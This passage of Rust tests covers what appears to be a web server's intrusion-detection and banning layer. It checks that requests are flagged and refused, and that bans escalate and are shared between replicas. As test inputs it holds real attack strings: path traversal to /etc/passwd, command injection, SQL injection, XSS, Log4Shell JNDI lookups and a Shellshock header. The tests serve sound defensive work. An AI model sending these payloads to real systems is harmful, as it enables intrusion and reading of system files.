        let rule = "ban for 10m doubling up to 1d after 2 failures";
        let s = security("ended.test", &format!(" {rule}\n exempt 10.0.0.0/8"));
        let client = ip("203.0.113.124");
        let ban = |client: IpAddr| {
            s.failed(client);
            s.failed(client);
            banned_for("ended.test", client).unwrap()
        };
        // What this replica remembers of the client: how many bans came
        // before the last, and for how many more minutes that counts.
        let remembered = |of: IpAddr| {
            let all = ended();
            let ban = all
                .iter()
                .find(|b| b.site == "ended.test" && b.client == of);
            ban.map(|b| (b.earlier, b.seconds_left.div_ceil(60)))
        };
        // Nothing while the ban lasts: that is told as a ban.
        assert_eq!(ban(client), (10, 0));
        assert_eq!(remembered(client), None);
        // Once it has ended, for a day more.
        later(&s, client, 10 * MINUTE);
        assert_eq!(remembered(client), Some((0, 24 * 60)));
        later(&s, client, 23 * 60 * MINUTE);
        assert_eq!(remembered(client), Some((0, 60)));
        later(&s, client, 60 * MINUTE);
        assert_eq!(remembered(client), None);
        assert_eq!(ban(client), (10, 0));
        assert_eq!(forget(client), 1);

        // A replica that has started since is told so, and makes the next
        // ban as long as one that was there all along.
        let other = ip("203.0.113.125");
        recall("ended.test", rule, other, 2, 3600);
        assert_eq!(remembered(other), Some((2, 60)));
        assert_eq!(banned_for("ended.test", other), None);
        assert!(s.banned(other).is_none());
        assert_eq!(ban(other), (80, 3));
        // While a ban is in force, that says more.
        recall("ended.test", rule, other, 9, 3600);
        assert_eq!(banned_for("ended.test", other), Some((80, 3)));
        // Of two that remember, the one that remembers more is right.
        later(&s, other, 80 * MINUTE);
        recall("ended.test", rule, other, 1, 60);
        assert_eq!(remembered(other), Some((3, 24 * 60)));
        recall("ended.test", rule, other, 5, 60);
        assert_eq!(remembered(other), Some((5, 24 * 60)));
        // It is believed for no longer than this replica would remember
        // itself,
        let third = ip("203.0.113.126");
        recall("ended.test", rule, third, 1, u64::MAX);
        assert_eq!(remembered(third), Some((1, 24 * 60)));
        // not about a client that the rules of the site leave alone, not
        // for a rule that this replica does not have,
        recall("ended.test", rule, ip("10.1.2.3"), 1, 3600);
        assert_eq!(remembered(ip("10.1.2.3")), None);
        recall("ended.test", "ban for 1h after 9 failures", client, 1, 3600);
        assert_eq!(remembered(client), None);
        // and not under a rule that makes no ban longer.
        let plain = "ban for 10m after 2 failures";
        let _s = security("ended-plain.test", &format!(" {plain}"));
        recall("ended-plain.test", plain, client, 3, 3600);
        assert!(!ended().iter().any(|b| b.site == "ended-plain.test"));
        // Lifting the bans of a client does not count what is over.
        assert_eq!(forget(other), 0);
    }

    #[test]
    fn a_ban_that_ended_outlasts_failures_in_a_full_table() {
        let at = 600_000;
        let failed = || {
            let mut offender = Offender::default();
            offender.failures.roll(10);
            offender.failures.current = 2;
            offender
        };
        // Banned once, or oftener in a row, and not so long ago that the
        // next ban would not be longer for it.
        let banned = |earlier: u8| Offender {
            until: at - 1,
            again: at + 500,
            earlier,
            ..Offender::default()
        };
        let remembered = |bans: &HashMap<IpAddr, Offender>, earlier: u8| {
            let them = bans
                .values()
                .filter(|o| o.again > at && o.earlier == earlier);
            them.count()
        };
        // Half of a full shard has failed twice, a quarter was banned once
        // and a quarter three times.
        let mut bans: HashMap<IpAddr, Offender> = HashMap::new();
        for n in 0..MAX_CLIENTS as u32 {
            let offender = match n % 4 {
                0 | 1 => failed(),
                2 => banned(0),
                _ => banned(2),
            };
            bans.insert(IpAddr::V4(n.into()), offender);
        }
        let mut no_room = [0, 0];
        // Those who only failed make way for a new client.
        assert!(entry(&mut bans, &mut no_room, ip("203.0.113.1"), at, 10, false).is_some());
        assert_eq!(bans.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(remembered(&bans, 0), MAX_CLIENTS / 4);
        assert_eq!(remembered(&bans, 2), MAX_CLIENTS / 4);
        // Where nobody is left but those who were banned, the ones banned
        // least often go first: for a client that is seen here, and for
        // one that another replica tells of.
        for heard in [false, true] {
            bans.retain(|_, o| o.again > at);
            let more = 0x0B00_0000 + 0x0100_0000 * u32::from(heard);
            for n in 0..(MAX_CLIENTS - bans.len()) as u32 {
                bans.insert(IpAddr::V4((more + n).into()), banned(2));
            }
            assert_eq!(bans.len(), MAX_CLIENTS);
            let once = remembered(&bans, 0);
            assert!(entry(&mut bans, &mut no_room, ip("203.0.113.2"), at, 10, heard).is_some());
            assert_eq!(remembered(&bans, 0), once - MAKE_ROOM);
            assert_eq!(remembered(&bans, 2), MAX_CLIENTS - once);
        }
        assert_eq!(no_room, [0, 0]);
        // Once the next ban would be no longer for them, they go like
        // anything that no longer matters: all at once.
        bans.retain(|_, o| o.again > at);
        for n in 0..(MAX_CLIENTS - bans.len()) as u32 {
            bans.insert(IpAddr::V4((0x0D00_0000 + n).into()), banned(1));
        }
        assert!(
            entry(
                &mut bans,
                &mut no_room,
                ip("203.0.113.3"),
                at + 500,
                12,
                false
            )
            .is_some()
        );
        assert_eq!(bans.len(), 1);
    }

    /// The name of a finding, as one that outlives the request it was in.
    fn finding(name: &str) -> &'static str {
        Finding::named(name).unwrap().name()
    }

    fn events_of(site: &str) -> Vec<(&'static str, &'static str, u64)> {
        events()
            .into_iter()
            .filter(|(name, rule, ..)| name == site && !matches!(*rule, "rate_limit" | "ban"))
            .map(|(_, rule, action, n)| (rule, action, n))
            .collect()
    }

    #[test]
    fn findings_lead_to_what_the_site_says() {
        let s = security(
            "protect.test",
            " protect {\n  long_uri strike\n }\n protect /uploads/* off\n protect /api/* {\n  scanner_path log\n }\n exempt 10.0.0.0/8",
        );
        let look = |path: &str, exempt: bool| {
            s.inspect(&request("GET", path), exempt)
                .map(|hit| (hit.what, finding(hit.rule), hit.refused, hit.strike))
        };
        assert_eq!(look("/", false), None);
        assert_eq!(
            look("/static/../../etc/passwd", false),
            Some(("refused", "path_traversal", true, true))
        );
        assert_eq!(
            look("/.env", false),
            Some(("refused", "scanner_path", true, true))
        );
        // Changed for part of the site, and switched off for another.
        assert_eq!(
            look("/api/.env", false),
            Some(("noted", "scanner_path", false, false))
        );
        assert_eq!(look("/uploads/..%2f..%2fetc/passwd", false), None);
        let long = format!("/cb?token={}", "a".repeat(3000));
        assert_eq!(
            look(&long, false),
            Some(("struck", "long_uri", false, true))
        );
        // Of two findings, the one that leads to more is the one reported.
        assert_eq!(
            look(&format!("/../{long}"), false),
            Some(("refused", "path_traversal", true, true))
        );
        // An exempt client is not refused, but what it sent is noted.
        assert_eq!(
            look("/.env", true),
            Some(("noted", "scanner_path", false, false))
        );
        // No method is a way round: a server that answers every method as
        // it answers `GET` hands `/.env` to `DELETE` and to `PROPFIND`.
        for method in ["X", "PATCH", "TRACE", "DELETE", "PROPFIND", "OPTIONS"] {
            assert!(
                s.inspect(&request(method, "/.env"), false).is_some(),
                "{method}"
            );
        }
        // Where files are shared, a file manager's own hidden files are
        // let through by the line for that part of the site.
        let shared = security(
            "dav.test",
            " protect\n protect /files/* {\n  scanner_path off\n }",
        );
        let dav = request("PROPFIND", "/files/.DS_Store");
        assert!(shared.inspect(&dav, false).is_none());
        assert_eq!(
            events_of("protect.test"),
            [
                ("path_traversal", "refused", 2),
                ("scanner_path", "refused", 7),
                ("scanner_path", "noted", 2),
                ("long_uri", "struck", 1),
            ]
        );
    }

    #[test]
    fn injections_strike_unless_the_site_is_strict() {
        let s = security(
            "injection.test",
            " protect\n protect /admin/* strict\n protect /search {\n  sql_injection off\n }",
        );
        let look = |uri: &str, exempt: bool| {
            let request = request("GET", uri);
            s.inspect(&request, exempt).map(|hit| {
                let param = hit.param.map(str::to_string);
                (hit.what, finding(hit.rule), hit.refused, hit.strike, param)
            })
        };
        let q = Some("q".to_string());
        // The request goes on, and counts.
        assert_eq!(
            look("/items?q=%27+or+1%3D1--", false),
            Some(("struck", "sql_injection", false, true, q.clone()))
        );
        assert_eq!(
            look("/items?a=1&q=%3Cscript%3Ealert(1)%3C/script%3E", false),
            Some(("struck", "xss", false, true, q.clone()))
        );
        assert_eq!(look("/items?q=O%27Reilly", false), None);
        // Where the site is strict, it does not go on.
        assert_eq!(
            look("/admin/users?q=1+union+select+1,2", false),
            Some(("refused", "sql_injection", true, true, q.clone()))
        );
        // Strict does not make more of what is only logged.
        assert_eq!(
            look("/admin/users?q=50%", false),
            Some(("noted", "odd_encoding", false, false, None))
        );
        // Switched off for one finding, the other is still looked for.
        assert_eq!(look("/search?q=select+*+from+users", false), None);
        assert_eq!(
            look("/search?q=%3Cscript%3E", false),
            Some(("struck", "xss", false, true, q.clone()))
        );
        // What is refused anyway is the bigger news than a strike.
        assert_eq!(
            look("/../x?q=%27+or+1%3D1--", false),
            Some(("refused", "path_traversal", true, true, None))
        );
        assert_eq!(
            look("/admin/x?q=%3Cscript%3E", true),
            Some(("noted", "xss", false, false, q))
        );
        assert_eq!(
            events_of("injection.test"),
            [
                ("path_traversal", "refused", 1),
                ("sql_injection", "refused", 1),
                ("sql_injection", "struck", 1),
                ("xss", "struck", 2),
                ("xss", "noted", 1),
                ("odd_encoding", "noted", 1),
            ]
        );

        // Ten of them, and the client is shut out.
        let client = ip("203.0.113.50");
        for _ in 0..10 {
            assert!(s.banned(client).is_none());
            let request = request("GET", "/items?id=1+or+1=1");
            let found = s.inspect(&request, false).map(|hit| hit.strike);
            assert!(
                s.answered(&request, "/items", 200, Some(client), found)
                    .is_none()
            );
        }
        assert!(s.banned(client).is_some());
        assert_eq!(unban(client), 1);
        // What was found in a request is not found again in its answer.
        let request = request("GET", "/.env");
        assert!(
            s.answered(&request, "/.env", 404, None, Some(false))
                .is_none()
        );
        assert!(s.answered(&request, "/.env", 404, None, None).is_some());
    }

    #[test]
    fn bodies_are_read_where_the_site_says() {
        let s = security(
            "bodies.test",
            " protect {\n  body on\n }\n protect /cms/* {\n  body off\n }\n protect /cms/import {\n  body on\n  large_body strike\n }\n protect /hooks/* off",
        );
        let post = |path: &str, kind: &str| {
            let request = http::Request::builder()
                .method("POST")
                .uri(path)
                .header("Content-Type", kind);
            request.body(()).unwrap().into_parts().0
        };
        let form = "application/x-www-form-urlencoded";
        let read_as = |kind: protect::Body, doubtful: bool, coded: bool| {
            Some(protect::Reading {
                kinds: vec![kind],
                doubtful,
                other: false,
                binary: false,
                coded,
                lenient: false,
            })
        };
        let read = |kind: protect::Body, doubtful: bool| read_as(kind, doubtful, false);
        assert_eq!(
            s.reads_body(&post("/login", form)),
            read(protect::Body::Form, false)
        );
        assert_eq!(
            s.reads_body(&post("/api", "application/json; charset=utf-8")),
            read(protect::Body::Json, false)
        );
        // A body of another kind, or of none, is read as what it is.
        let other = Some(protect::Reading::other());
        assert_eq!(s.reads_body(&post("/login", "text/plain")), other);
        assert_eq!(s.reads_body(&request("POST", "/login")), other);
        // Not everywhere.
        assert_eq!(s.reads_body(&post("/cms/post", form)), None);
        assert!(s.reads_body(&post("/cms/import", form)).is_some());
        assert_eq!(s.reads_body(&post("/hooks/x", form)), None);
        // A site that does not ask reads none.
        let plain = security("no-bodies.test", " protect");
        assert_eq!(plain.reads_body(&post("/login", form)), None);
        // One the application may read otherwise is read as it is, and is
        // doubtful: compressed, or of two types (review C3 d and f). One
        // compressed, or in a character set that hides ASCII, is coded
        // besides: a `content_type` finding (review of 2026-12-13).
        let mut coded = post("/login", form);
        for (coding, doubtful) in [
            ("gzip", true),
            ("identity, gzip", true),
            ("identity", false),
            ("", false),
        ] {
            let coding = coding.parse().unwrap();
            coded.headers.insert("content-encoding", coding);
            let read = read_as(protect::Body::Form, doubtful, doubtful);
            assert_eq!(s.reads_body(&coded), read);
        }
        for (kind, coded) in [
            ("application/json; charset=utf-16", true),
            ("application/json; charset=UTF-7", true),
            ("application/json; charset=ibm037", true),
            ("application/json; charset=utf-8; charset=utf-8", true),
            ("application/json; charset=Shift_JIS", false),
            ("application/json; charset=\"windows-1252\"", false),
            // However it is hidden from how options are split.
            ("application/json; charset*=utf-16", true),
            ("application/json; charset*=utf-8''", true),
            (
                "application/x-www-form-urlencoded; x=a\\\"; charset=utf-16",
                true,
            ),
            ("application/json; x=\"a;charset=utf-16\"", true),
            ("application/json; CHARSET = utf-16", true),
            ("application/json; charset=binary", false),
            ("application/json; charset=", false),
        ] {
            let reading = s.reads_body(&post("/api", kind)).unwrap();
            assert_eq!(reading.coded, coded, "{kind}");
        }
        // Whatever the type says, or if it says none.
        let mut packed = post("/login", "text/plain");
        packed
            .headers
            .insert("content-encoding", "br".parse().unwrap());
        assert!(s.reads_body(&packed).unwrap().coded);
        assert!(
            s.reads_body(&post("/x", "text/plain; charset=utf-16le"))
                .unwrap()
                .coded
        );
        // Compressed, a body of a type that is not text goes on as it is,
        // as one of no type does not; S3's framing is no compression.
        for (kind, coding, coded) in [
            ("application/x-protobuf", "snappy", false),
            ("application/x-sentry-envelope", "gzip", false),
            ("application/octet-stream; charset=binary", "gzip", false),
            ("text/xml", "gzip", true),
            ("application/x-anything", "gzip", true),
            ("application/grpc+proto", "gzip", false),
            ("application/x-protobuf, application/json", "gzip", true),
            (form, "aws-chunked", false),
            (form, "aws-chunked, gzip", true),
        ] {
            let mut sent = post("/x", kind);
            sent.headers
                .insert("content-encoding", coding.parse().unwrap());
            assert_eq!(s.reads_body(&sent).unwrap().coded, coded, "{kind} {coding}");
        }
        let mut untyped = post("/x", form);
        untyped.headers.remove("content-type");
        untyped
            .headers
            .insert("content-encoding", "gzip".parse().unwrap());
        assert!(s.reads_body(&untyped).unwrap().coded);
        // JSON in UTF-16 that no type says is refused as one that does.
        let wide = protect::InBody {
            wide: true,
            ..Default::default()
        };
        let hit = s
            .inspect_body(&post("/api", form), Some(&wide), false)
            .unwrap();
        assert_eq!((hit.rule, hit.refused), ("content_type", true));
        let mut two = post("/login", "text/plain");
        two.headers.append("content-type", form.parse().unwrap());
        assert_eq!(s.reads_body(&two), read(protect::Body::Form, true));
        // A type with a byte above ASCII is read all the same, and is
        // doubtful: PHP may take another boundary from it.
        let mut odd = post("/login", form);
        let kind = http::HeaderValue::from_bytes(b"application/x-www-form-urlencoded; x=\xff");
        odd.headers.insert("content-type", kind.unwrap());
        assert_eq!(s.reads_body(&odd), read(protect::Body::Form, true));

        let found = protect::InBody {
            sql: Some("password".into()),
            ..Default::default()
        };
        let look = |path: &str, found: Option<&protect::InBody>, exempt: bool| {
            let request = post(path, form);
            s.inspect_body(&request, found, exempt).map(|hit| {
                let param = hit.param.map(str::to_string);
                (hit.what, finding(hit.rule), hit.strike, hit.body, param)
            })
        };
        assert_eq!(
            look("/login", Some(&found), false),
            Some((
                "struck",
                "sql_injection",
                true,
                true,
                Some("password".into())
            ))
        );
        assert_eq!(
            look("/login", Some(&found), true),
            Some((
                "noted",
                "sql_injection",
                false,
                true,
                Some("password".into())
            ))
        );
        assert_eq!(
            look("/login", Some(&protect::InBody::default()), false),
            None
        );
        // The log names a field, never what it held: a "name" that is
        // what was meant to be a value, as in JSON sent as a form, is not
        // written.
        for (body, kind) in [
            (
                r#"{"password":"hunter2","note":"a=<script>alert(1)</script>"}"#,
                protect::Body::Form,
            ),
            ("note=<script>alert(1)</script>", protect::Body::Form),
            (
                "user%5Bemail%5D=<script>alert(1)</script>",
                protect::Body::Form,
            ),
            (
                "%7B%22password%22%3A%22hunter2%22=<script>alert(1)</script>",
                protect::Body::Form,
            ),
            ("user[email]=x' or 1=1--", protect::Body::Form),
        ] {
            let found = protect::inspect_body(&kind, body.as_bytes());
            let param = look("/login", Some(&found), false).and_then(|hit| hit.4);
            let param = param.expect(body);
            assert!(!param.contains("hunter2"), "{body}: {param}");
            if !body.starts_with(['{', '%']) {
                assert!(body.starts_with(&param), "{body}: {param}");
            }
        }
        // A body that could not be read is noted, or what the site says.
        assert_eq!(
            look("/login", None, false),
            Some(("noted", "large_body", false, true, None))
        );
        assert_eq!(
            look("/cms/import", None, false),
            Some(("struck", "large_body", true, true, None))
        );
        // So is one with a value too long to be read to its end.
        let cut = protect::InBody {
            unread: true,
            ..Default::default()
        };
        assert_eq!(
            look("/login", Some(&cut), false),
            Some(("noted", "large_body", false, true, None))
        );
    }

    /// Where what would strike is refused, a body that cannot be read is
    /// not passed on unread either, unless the site says what else is
    /// done with one: padding a body is otherwise the way past.
    #[test]
    fn a_body_that_cannot_be_read_is_refused_where_the_site_is_strict() {
        let s = security(
            "strict-bodies.test",
            " protect strict {\n  body on\n }\n protect /upload/* {\n  large_body log\n }\n \
             protect /quiet/* {\n  large_body off\n }",
        );
        let look = |s: &Security, path: &str, found: Option<&protect::InBody>| {
            let request = http::Request::builder()
                .method("POST")
                .uri(path)
                .header("Content-Type", "application/json");
            let request = request.body(()).unwrap().into_parts().0;
            (s.inspect_body(&request, found, false)).map(|hit| (hit.what, finding(hit.rule)))
        };
        // Too long, or without a length.
        assert_eq!(look(&s, "/login", None), Some(("refused", "large_body")));
        // Read, but perhaps not as the application reads it.
        let doubtful = protect::InBody {
            unread: true,
            ..Default::default()
        };
        assert_eq!(
            look(&s, "/login", Some(&doubtful)),
            Some(("refused", "large_body"))
        );
        assert_eq!(look(&s, "/login", Some(&protect::InBody::default())), None);
        // Where the site says what is done with one, that is done.
        assert_eq!(look(&s, "/upload/x", None), Some(("noted", "large_body")));
        assert_eq!(look(&s, "/quiet/x", None), None);
        // Said for the whole site, it holds for the part that is strict.
        let s = security(
            "strict-part.test",
            " protect {\n  body on\n  large_body log\n }\n protect /admin/* strict",
        );
        assert_eq!(look(&s, "/admin/x", None), Some(("noted", "large_body")));
        // And a site that is not strict notes it, as before.
        let s = security("lax-bodies.test", " protect {\n  body on\n }");
        assert_eq!(look(&s, "/login", None), Some(("noted", "large_body")));
        // There, a line that says so anyway is no other way of doing
        // things: a path that reads two ways across it is one request.
        let s = security(
            "said-bodies.test",
            " protect {\n  body on\n }\n protect /api/* {\n  large_body log\n }",
        );
        let request = |path: &str| {
            let request = http::Request::builder().uri(path);
            request.body(()).unwrap().into_parts().0
        };
        let policy = |path: &str| s.policy(path, &request(path));
        assert!(policy("/api/x").is_some() && policy("/api/x") == policy("/other"));
        let strict = security(
            "strict-said.test",
            " protect strict {\n  body on\n }\n protect /api/* {\n  large_body log\n }",
        );
        let policy = |path: &str| strict.policy(path, &request(path));
        assert!(policy("/api/x") != policy("/other"));
    }

    /// No client sends two `Content-Type`s: of two, one application reads
    /// the first and another the last, and what is read here may be the
    /// other one's.
    #[test]
    fn two_content_types_are_refused() {
        let s = security(
            "types.test",
            " protect\n protect /lax/* {\n  content_type log\n }\n protect /off/* {\n  content_type off\n }",
        );
        let post = |path: &str, kinds: &[&str]| {
            let mut request = http::Request::builder().method("POST").uri(path);
            for kind in kinds {
                request = request.header("Content-Type", *kind);
            }
            request.body(()).unwrap().into_parts().0
        };
        let look = |path: &str, kinds: &[&str], exempt: bool| {
            (s.inspect(&post(path, kinds), exempt)).map(|hit| (hit.what, finding(hit.rule)))
        };
        let two = ["text/plain", "application/json"];
        assert_eq!(look("/a", &two, false), Some(("refused", "content_type")));
        assert_eq!(
            look(
                "/a",
                &[
                    "multipart/form-data; boundary=a",
                    "multipart/form-data; boundary=b"
                ],
                false
            ),
            Some(("refused", "content_type"))
        );
        assert_eq!(look("/a", &["application/json"], false), None);
        assert_eq!(look("/a", &[], false), None);
        // One header that says two types is one header, read as far as an
        // application reads it.
        assert_eq!(look("/a", &["application/json, text/plain"], false), None);
        assert_eq!(look("/lax/a", &two, false), Some(("noted", "content_type")));
        assert_eq!(look("/off/a", &two, false), None);
        assert_eq!(look("/a", &two, true), Some(("noted", "content_type")));
        // Of two findings, the one written first among those that lead to
        // as much is the one reported.
        assert_eq!(
            look("/.env", &two, false),
            Some(("refused", "scanner_path"))
        );
    }

    #[test]
    fn files_commands_and_exploits_lead_to_what_they_are_set_to() {
        let s = security("protect-more.test", " protect {\n  body on\n }");
        let client = ip("203.0.113.77");
        let look = |path: &str, header: Option<(&'static str, &str)>| {
            let mut req = request("GET", path);
            if let Some((name, value)) = header {
                req.headers.insert(name, value.parse().unwrap());
            }
            let policy = s.policy(req.uri.path(), &req).unwrap();
            s.inspect_under(&req, policy, false, Some(client))
                .map(|hit| {
                    let param = hit.param.map(str::to_string);
                    (hit.what, finding(hit.rule), hit.refused, hit.strike, param)
                })
        };
        let at = |place: &str| Some(place.to_string());
        assert_eq!(
            look("/view?file=../../../etc/passwd", None),
            Some(("struck", "file_inclusion", false, true, at("file")))
        );
        assert_eq!(
            look("/ping?host=x;cat+/etc/passwd", None),
            Some(("struck", "command_injection", false, true, at("host")))
        );
        assert_eq!(
            look("/x?q=$%7Bjndi:ldap://203.0.113.9/a%7D", None),
            Some(("refused", "exploit", true, true, at("q")))
        );
        // The first half of a lookup that an `&` cuts in two is one by
        // itself: a lookup left open in an open one.
        assert_eq!(
            look("/x?q=$%7B$%7Bx&:-j%7Dndi:ldap://203.0.113.9/a%7D", None),
            Some(("refused", "exploit", true, true, at("q")))
        );
        assert_eq!(
            look("/", Some(("x-api-version", "${jndi:ldap://203.0.113.9/a}"))),
            Some(("refused", "exploit", true, true, at("(header)")))
        );
        // The same value is a command too, which only strikes: the request
        // is refused for what it is, and counts towards the ban.
        assert_eq!(
            look("/", Some(("user-agent", "() { :; }; /bin/cat /etc/passwd"))),
            Some(("refused", "exploit", true, true, at("(user-agent)")))
        );
        // Sent again, it is refused again, and counts no more.
        assert_eq!(
            look("/", Some(("user-agent", "() { :; }; /bin/cat /etc/passwd"))),
            Some(("refused", "exploit", true, false, at("(user-agent)")))
        );

        // And in a body.
        let post = http::Request::builder()
            .method("POST")
            .uri("/api")
            .header("Content-Type", "application/json");
        let post = post.body(()).unwrap().into_parts().0;
        let body = |found: protect::InBody| {
            s.inspect_body(&post, Some(&found), false).map(|hit| {
                let param = hit.param.map(str::to_string);
                (hit.what, finding(hit.rule), hit.refused, hit.strike, param)
            })
        };
        let read = |text: &str| {
            (protect::Reading::of(["application/json"]).unwrap()).inspect(text.as_bytes())
        };
        assert_eq!(
            body(read(r#"{"file":"../../../etc/passwd"}"#)),
            Some(("struck", "file_inclusion", false, true, at("file")))
        );
        assert_eq!(
            body(read(r#"{"host":"x; cat /etc/passwd"}"#)),
            Some(("struck", "command_injection", false, true, at("host")))
        );
        assert_eq!(
            body(read(
                r#"{"user":"${jndi:ldap://203.0.113.9/a}","file":"../../../etc/passwd"}"#
            )),
            Some(("refused", "exploit", true, true, at("user")))
        );
    }

    #[test]
    fn count_mode_notes_what_findings_would_do() {
        let s = security(
            "protect-count.test",
            " protect count\n protect /login/* on\n protect /quiet/* {\n  path_traversal off\n }",
        );
        let look = |path: &str| {
            s.inspect(&request("GET", path), false)
                .map(|hit| (hit.what, finding(hit.rule), hit.refused, hit.strike))
        };
        assert_eq!(
            look("/a/../b"),
            Some(("would_refuse", "path_traversal", false, false))
        );
        assert_eq!(look("/a%zz"), Some(("noted", "odd_encoding", false, false)));
        // A line for part of the site keeps the mode unless it names one.
        assert_eq!(look("/quiet/../b"), None);
        assert_eq!(
            look("/quiet/.env/x"),
            Some(("would_refuse", "scanner_path", false, false))
        );
        // And one that names it is on its own.
        assert_eq!(
            look("/login/a%00"),
            Some(("refused", "null_byte", true, true))
        );
        let client = ip("203.0.113.40");
        let missing = request("GET", "/wp-login.php");
        let hit = s.answered(&missing, "/wp-login.php", 404, Some(client), None);
        assert_eq!(
            hit.map(|h| (h.what, h.strike)),
            Some(("would_strike", false))
        );
        assert_eq!(
            events_of("protect-count.test"),
            [
                ("path_traversal", "counted", 1),
                ("null_byte", "refused", 1),
                ("scanner_path", "counted", 1),
                ("probing", "counted", 1),
                ("odd_encoding", "noted", 1),
            ]
        );
    }

    #[test]
    fn probes_and_findings_count_towards_a_ban() {
        let s = security("probing.test", " protect");
        // A client with no address is refused where a rule that goes by
        // it could refuse it: here, the ban that protect brings.
        let refuses = |s: &Security, path: &str| {
            let plain = crate::path::plain(path).unwrap();
            let loose = crate::path::loose(&plain).unwrap();
            s.refuses_by_address(&request("GET", &plain), &loose)
        };
        assert!(refuses(&s, "/"));
        assert!(!refuses(&security("nothing.test", ""), "/"));
        // Nor is it let off as one that `exempt` names.
        let exempting = security("exempt.test", " protect\n exempt 10.0.0.0/8");
        assert!(exempting.exempts(Some(ip("10.1.2.3"))) && !exempting.exempts(None));
        // Not where everything is only counted, nor beside a limit's path.
        for only_counting in [
            " protect count",
            " rate_limit 5/min count",
            " ban for 1h after 5 failures count",
        ] {
            assert!(
                !refuses(&security("count.test", only_counting), "/"),
                "{only_counting}"
            );
        }
        let login = security("login.test", " rate_limit /login 5/min");
        assert!(refuses(&login, "/login") && refuses(&login, "/LOGIN") && !refuses(&login, "/"));
        assert!(refuses(
            &security("ban.test", " ban for 1h after 5 failures"),
            "/"
        ));
        let client = ip("203.0.113.41");
        let probe = |path: &str, status: u16, client: Option<IpAddr>| {
            s.answered(&request("GET", path), path, status, client, None)
                .map(|hit| (hit.what, hit.rule))
        };
        // Missing things that no scanner asks for are nobody's business,
        // and neither is a scanner's target that is there.
        assert_eq!(probe("/api/users/alice", 404, Some(client)), None);
        assert_eq!(probe("/index.php", 200, Some(client)), None);
        // A scanner's target that is not there is one by any method.
        for (method, path, client) in [
            ("X", "/old/odd.php", "203.0.113.42"),
            ("PROPFIND", "/files/.DS_Store", "203.0.113.44"),
            ("DELETE", "/backup.sql", "203.0.113.45"),
        ] {
            assert_eq!(
                s.answered(&request(method, path), path, 404, Some(ip(client)), None)
                    .map(|hit| (hit.what, hit.rule)),
                Some(("struck", "probing")),
                "{method}"
            );
        }
        // Where files are shared, what a file manager asks for while it
        // looks around is let off by the line for that part of the site.
        let shared = security(
            "dav-probing.test",
            " protect\n protect /files/* {\n  probing off\n }",
        );
        let dav = request("PROPFIND", "/files/.DS_Store");
        assert!((shared.answered(&dav, "/files/.DS_Store", 404, Some(client), None)).is_none());
        // A wiki's pages that are not there are one script asked for.
        let reader = Some(ip("203.0.113.43"));
        assert_eq!(
            probe("/index.php/Missing_Page", 404, reader),
            Some(("struck", "probing"))
        );
        for page in ["/index.php/Another", "/index.php/s/gone", "/INDEX.php;x/y"] {
            assert_eq!(probe(page, 404, reader), None, "{page}");
        }
        // The ban that protect brings does not count refusals by status.
        assert_eq!(probe("/admin", 403, Some(client)), None);
        // The same missing thing counts once, however often it is asked for.
        assert_eq!(
            probe("/old/index.php", 404, Some(client)),
            Some(("struck", "probing"))
        );
        for _ in 0..20 {
            assert_eq!(probe("/old/index.php", 404, Some(client)), None);
        }
        assert!(s.banned(client).is_none());
        // One thing after another is a scanner: with what was found in a
        // request itself, the tenth failure is the last.
        for n in 0..7 {
            let path = format!("/wp-content/plugins/p{n}/shell.php");
            assert_eq!(
                probe(&path, 404, Some(client)),
                Some(("struck", "probing")),
                "{n}"
            );
        }
        assert!(s.banned(client).is_none());
        let traversal = request("GET", "/../x");
        for _ in 0..2 {
            assert!(s.inspect(&traversal, false).unwrap().strike);
            assert_eq!(
                s.answered(&traversal, "/../x", 403, Some(client), Some(true))
                    .map(|h| h.what),
                None
            );
        }
        let hit = s.banned(client).unwrap();
        assert_eq!(
            (hit.what, hit.rule),
            ("banned", "ban for 15m after 10 failures")
        );
        // Someone else is not affected; an exempt client is only noted.
        assert!(s.banned(ip("203.0.113.42")).is_none());
        assert_eq!(probe("/x.php", 404, None), Some(("noted", "probing")));
        assert_eq!(unban(client), 1);

        // With probing off, nothing is found in an answer.
        let off = security("probing-off.test", " protect {\n  probing off\n }");
        let path = "/wp-login.php";
        let hit = off.answered(&request("GET", path), path, 404, Some(client), None);
        assert!(hit.is_none());
    }

    #[test]
    fn the_bans_can_be_read_a_part_at_a_time() {
        let rule = "ban for 10m after 3 failures";
        let _kept = security("parts.test", &format!(" {rule}"));
        let clients: Vec<IpAddr> = (0..2000u32)
            .map(|n| IpAddr::V4((0xC612_0000 + n * 256).into()))
            .collect();
        for client in &clients {
            assert!(learn("parts.test", rule, *client, 600, 0));
        }
        // Every ban is in one part and no other, and they are spread over
        // the parts.
        let mut found = Vec::new();
        let mut parts_used = 0;
        for part in 0..PARTS {
            let here = bans_in(part);
            let here = here.iter().filter(|ban| ban.site == "parts.test");
            let before = found.len();
            found.extend(here.map(|ban| ban.client));
            parts_used += usize::from(found.len() > before);
        }
        assert_eq!(found.len(), clients.len());
        let found: std::collections::HashSet<IpAddr> = found.into_iter().collect();
        assert_eq!(found, clients.iter().copied().collect());
        assert_eq!(parts_used, PARTS);
        // All of them together are the same bans.
        let all = bans();
        let all = all.iter().filter(|ban| ban.site == "parts.test");
        assert_eq!(all.count(), clients.len());
        assert!(bans_in(PARTS).is_empty());
    }

    #[test]
    fn bans_come_from_other_replicas() {
        let rule = "ban for 10m after 3 failures";
        let s = security("learn.test", &format!(" {rule}\n exempt 10.0.0.0/8"));
        // An address of its own: lifting a ban lifts it on every site, and the
        // tests share their sites with each other.
        let client = ip("203.0.113.77");
        // A rule this replica does not have is not taken up.
        assert!(!learn(
            "learn.test",
            "ban for 1h after 9 failures",
            client,
            60,
            0
        ));
        assert!(!learn("elsewhere.test", rule, client, 60, 0));
        assert!(s.banned(client).is_none());

        assert!(learn("learn.test", rule, client, 60, 0));
        assert!(s.banned(client).is_some());
        let left = |of: IpAddr| {
            let all = bans();
            let ban = all
                .iter()
                .find(|b| b.site == "learn.test" && b.client == of);
            ban.map(|b| b.seconds_left)
        };
        assert!((55..=60).contains(&left(client).unwrap()));
        // The same ban, heard again from another replica a moment later,
        // is not news.
        assert!(!learn("learn.test", rule, client, 60, 0));
        assert!(!learn("learn.test", rule, client, 61, 0));
        // A shorter one changes nothing; a longer one extends it.
        assert!(!learn("learn.test", rule, client, 30, 0));
        assert!(learn("learn.test", rule, client, 500, 0));
        assert!((490..=500).contains(&left(client).unwrap()));
        // Nobody is banned on another's word for longer than the rule
        // here bans for, whatever the other says.
